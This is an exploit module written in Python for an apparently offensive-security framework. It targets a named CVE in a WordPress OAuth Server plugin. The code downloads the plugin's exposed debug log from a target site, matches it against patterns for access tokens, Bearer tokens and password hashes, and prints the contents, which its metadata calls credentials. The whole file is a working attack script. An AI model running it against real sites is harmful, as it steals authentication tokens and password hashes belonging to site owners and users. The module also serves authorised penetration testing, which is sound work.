#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-19715 — WP OAuth Server debug log sensitive data read."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_LOG = "/wp-content/uploads/miniorange-oauth-20-server/error-logs/wp_oauth_server_errors.log"
_PATTERNS = (
    r'\[access_token\] => [A-Za-z0-9_.-]{15,}',
    r'"access_token"\s*:\s*"[A-Za-z0-9_.-]{15,}"',
    r'access_token[=:]\s*[A-Za-z0-9_.-]{15,}',
    r'\$P\$[A-Za-z0-9./]{20,}',
    r'\$2[aby]\$[0-9]{2}\$[A-Za-z0-9./]{53}',
    r'Bearer\s+[A-Za-z0-9_.-]{20,}',
)


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "WP OAuth Server CVE-2026-19715 log disclosure",
        "description": "Downloads legacy OAuth debug log and scans for tokens or password hashes.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-19715"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-19715"],
        "tags": ["wordpress", "disclosure", "cve-2026-19715", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["credentials", "sensitive_data"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/wp_oauth_server_cve_2026_19715_detect",
                ],
            },
        },
    }

    output_limit = OptInteger(4096, "Print limit", required=False, advanced=True)

    def run(self):
        r = self.http_request("GET", _LOG, allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            print_error("Log not reachable")
            return False
        body = r.text or ""
        if not any(re.search(p, body) for p in _PATTERNS):
            print_error("No sensitive patterns in log")
            return False
        lim = int(self.output_limit or 4096)
        print_success("OAuth debug log contains sensitive material")
        print_status(body if lim <= 0 else body[:lim])
        self.set_info(severity="high", cve="CVE-2026-19715")
        return True